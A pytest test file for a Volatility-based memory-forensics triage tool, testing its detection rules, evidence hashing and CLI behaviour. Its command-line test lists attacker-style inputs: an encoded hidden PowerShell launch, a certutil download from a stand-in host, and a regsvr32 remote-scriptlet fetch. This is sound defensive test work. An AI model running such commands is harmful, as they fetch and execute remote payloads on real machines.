import json
import os
import shutil
import stat
import subprocess
import sys
from pathlib import Path

import pytest

from voltriage import cli, rules, runner

HERE = Path(__file__).parent
FIX = HERE / "fixtures"
FAKE_VOL = str(HERE / "fake_vol.py")


def case_from(fixture: str, tmp_path: Path) -> Path:
    """A case directory holding fixture output in raw/, without a manifest."""
    case = tmp_path / fixture
    shutil.copytree(FIX / fixture, case / "raw")
    return case


def triples(a):
    return {(f.rule, f.severity, f.pid) for f in a.findings}


# ---------------------------------------------------------------- rules ----

def test_compromised_every_planted_artefact_found(tmp_path):
    a = rules.analyze(case_from("compromised", tmp_path))
    got = triples(a)
    expected = {
        ("parent", "high", 3100),       # lsass under explorer
        ("instances", "high", None),    # two lsass
        ("path", "high", 3100),         # lsass from C:\Users\Public
        ("masquerade", "high", 3200),   # scvhost.exe
        ("lineage", "high", 3400),      # WINWORD -> powershell
        ("cmdline", "high", 3400),      # -enc
        ("hidden", "high", 3500),       # psscan only, still running
        ("injection", "high", 2600),    # MZ in notepad
        ("network", "high", 2600),      # notepad to the internet
        ("network", "high", 3400),      # powershell to the internet
    }
    assert expected <= got, expected - got
    poi = [pid for pid, _ in a.pids_of_interest()]
    assert set(poi) == {3100, 3400, 2600}


def test_clean_windows7_layout_has_no_high_or_medium_except_browsing(tmp_path):
    a = rules.analyze(case_from("clean", tmp_path))
    serious = [f for f in a.findings if f.severity in ("high", "medium")]
    assert [(f.rule, f.process) for f in serious] == [("network", "iexplore.exe")]
    assert a.pids_of_interest() == []
    # exited processes are reported as info, not as hidden
    assert all(f.severity == "info" for f in a.findings if f.rule == "hidden")


def test_jit_process_malfind_without_mz_is_low(tmp_path):
    a = rules.analyze(case_from("clean", tmp_path))
    inj = [f for f in a.findings if f.rule == "injection"]
    assert [(f.process, f.severity) for f in inj] == [("iexplore.exe", "low")]


def test_pid_reuse_is_not_a_parent():
    child = rules.Proc(500, 400, "services.exe", "2019-01-01T00:00:05+00:00", None, 1, {"pslist"})
    # PID 400 now belongs to a process started *after* services.exe
    impostor = rules.Proc(400, 4, "notepad.exe", "2019-01-01T01:00:00+00:00", None, 2, {"pslist"})
    assert rules.parent_of(child, {400: impostor, 500: child}) is None


def test_lsass_with_reused_parent_pid_is_flagged_as_orphan():
    lsass = rules.Proc(516, 400, "lsass.exe", "2019-01-01T00:00:05+00:00", None, 1, {"pslist"})
    later = rules.Proc(400, 4, "cmd.exe", "2019-01-01T02:00:00+00:00", None, 2, {"pslist"})
    by_pid = {516: lsass, 400: later}
    found = rules.rule_parents(by_pid, [lsass, later])
    assert len(found) == 1 and "none" in found[0].title


@pytest.mark.parametrize("name,flag", [
    ("scvhost.exe", True), ("svch0st.exe", True), ("lsasss.exe", True), ("csrsss.exe", True),
    ("iexplore.exe", False), ("conhost.exe", False), ("dwm.exe", False), ("chrome.exe", False),
    ("svchost.exe", False), ("SearchIndexer.", False), ("taskhostw.exe", False),
])
def test_masquerade(name, flag):
    p = rules.Proc(10, 4, name, None, None, None, {"pslist"})
    assert bool(rules.rule_masquerade({10: p}, [p])) is flag


@pytest.mark.parametrize("addr,external", [
    ("8.8.8.8", True), ("1.2.3.4", True), ("2606:4700::1111", True),
    ("10.0.2.15", False), ("192.168.1.5", False), ("172.16.0.1", False), ("127.0.0.1", False),
    ("169.254.1.1", False), ("0.0.0.0", False), ("::", False), ("::1", False), ("*", False),
    ("fe80::1%11", False), ("::ffff:10.0.0.1", False), ("::ffff:8.8.8.8", True),
    ("100.64.0.1", False), (None, False), ("garbage", False),
])
def test_external_address(addr, external):
    assert rules._is_external(addr) is external


@pytest.mark.parametrize("args,expect", [
    ("powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", "high"),
    ("certutil.exe -urlcache -split -f http://x/a.exe a.exe", "high"),
    ("regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll", "high"),
    ("C:\\Users\\bob\\AppData\\Local\\Temp\\upd.exe", "low"),
    ("C:\\Windows\\system32\\svchost.exe -k netsvcs", None),
    ('"C:\\Program Files\\Mozilla Firefox\\firefox.exe" -contentproc', None),
])
def test_cmdline_patterns(args, expect):
    found = rules.rule_cmdline({}, [], {1: args})
    assert (found[0].severity if found else None) == expect


def test_unreadable_cmdline_is_ignored():
    idx = rules._cmdline_index([{"PID": 1, "Args": "Required memory at 0x7ff is not valid (process exited?)"},
                                {"PID": 2, "Args": None}, {"PID": 3, "Args": "x.exe"}])
    assert idx == {3: "x.exe"}


def test_flatten_nested_children():
    rows = [{"PID": 1, "__children": [{"PID": 2, "__children": [{"PID": 3, "__children": []}]}]}]
    assert [r["PID"] for r in rules.flatten(rows)] == [1, 2, 3]


# ----------------------------------------------------- evidence handling ----

@pytest.fixture
def image(tmp_path):
    p = tmp_path / "mem.raw"
    p.write_bytes(os.urandom(1 << 20))
    return p


def run_cli(args, fixture="compromised", fail=None):
    env = dict(os.environ, FAKE_VOL_DIR=str(FIX / fixture), PYTHONPATH=str(HERE.parent))
    if fail:
        env["FAKE_VOL_FAIL"] = fail
    return subprocess.run([sys.executable, "-m", "voltriage", *args],
                          capture_output=True, text=True, env=env, cwd=HERE.parent)


def test_triage_end_to_end_preserves_evidence(tmp_path, image):
    case = tmp_path / "case"
    r = run_cli(["triage", str(image), "-o", str(case), "--vol", FAKE_VOL, "--case-id", "T1"])
    assert r.returncode == 0, r.stderr + r.stdout
    m = json.loads((case / "manifest.json").read_text())
    assert m["case_id"] == "T1" and m["image_unchanged"] is True
    assert m["image_hashes_before"]["sha256"] == runner.sha256_file(image)
    assert [p["key"] for p in m["plugins"]] == ["pslist", "psscan", "cmdline", "netscan", "malfind"]
    assert m["plugins"][-1]["plugin"] == "windows.malware.malfind.Malfind"
    for p in m["plugins"]:
        raw = case / p["stdout_file"]
        assert raw.read_bytes() == (FIX / "compromised" / f"{p['key']}.json").read_bytes()
        assert not raw.stat().st_mode & (stat.S_IWUSR | stat.S_IWGRP | stat.S_IWOTH)
        assert p["parsed_ok"] and p["error"] is None and p["exit_code"] == 0
    assert runner.verify(case) == []
    report = (case / "analysis" / "report.md").read_text()
    assert "lsass.exe [3100]" in report and "| HIGH | injection | 2600 |" in report
    fj = json.loads((case / "analysis" / "findings.json").read_text())
    assert fj["image_sha256"] == m["image_hashes_before"]["sha256"]


def test_tampered_raw_output_is_detected_and_analysis_refused(tmp_path, image):
    case = tmp_path / "case"
    assert run_cli(["run", str(image), "-o", str(case), "--vol", FAKE_VOL]).returncode == 0
    raw = case / "raw" / "netscan.json"
    raw.chmod(0o644)
    raw.write_text(raw.read_text().replace("1.2.3.4", "10.9.9.9"))
    assert runner.verify(case) == ["raw/netscan.json hash mismatch"]
    r = run_cli(["analyze", str(case)])
    assert r.returncode == 3 and "verification failed" in r.stderr
    assert run_cli(["verify", str(case)]).returncode == 1


def test_failed_plugin_is_recorded_not_fatal(tmp_path, image):
    case = tmp_path / "case"
    r = run_cli(["triage", str(image), "-o", str(case), "--vol", FAKE_VOL], fail="netscan")
    assert r.returncode == 0
    m = json.loads((case / "manifest.json").read_text())
    ns = next(p for p in m["plugins"] if p["key"] == "netscan")
    assert ns["exit_code"] == 1 and not ns["parsed_ok"] and ns["error"]
    assert "Unsatisfied requirement" in (case / "raw" / "netscan.json").read_text()
    assert "no usable output from: netscan" in r.stdout
    assert "Missing or unreadable plugin output: netscan" in (case / "analysis" / "report.md").read_text()


def test_refuses_to_overwrite_existing_case(tmp_path, image):
    case = tmp_path / "case"
    case.mkdir()
    (case / "something").write_text("x")
    r = run_cli(["run", str(image), "-o", str(case), "--vol", FAKE_VOL])
    assert r.returncode == 2 and "refusing to overwrite" in r.stderr


def test_older_volatility_plugin_names_are_resolved():
    old_help = "Volatility 3 Framework 2.5.0\n  windows.malfind.Malfind\n  windows.pslist.PsList"
    assert runner.resolve_plugins(old_help)["malfind"] == "windows.malfind.Malfind"
    new_help = old_help + "\n  windows.malware.malfind.Malfind"
    assert runner.resolve_plugins(new_help)["malfind"] == "windows.malware.malfind.Malfind"


def test_missing_volatility_gives_clear_error(tmp_path, image, capsys):
    assert cli.main(["run", str(image), "-o", str(tmp_path / "c"), "--vol", "no-such-vol"]) == 2
    assert "not found on PATH" in capsys.readouterr().err
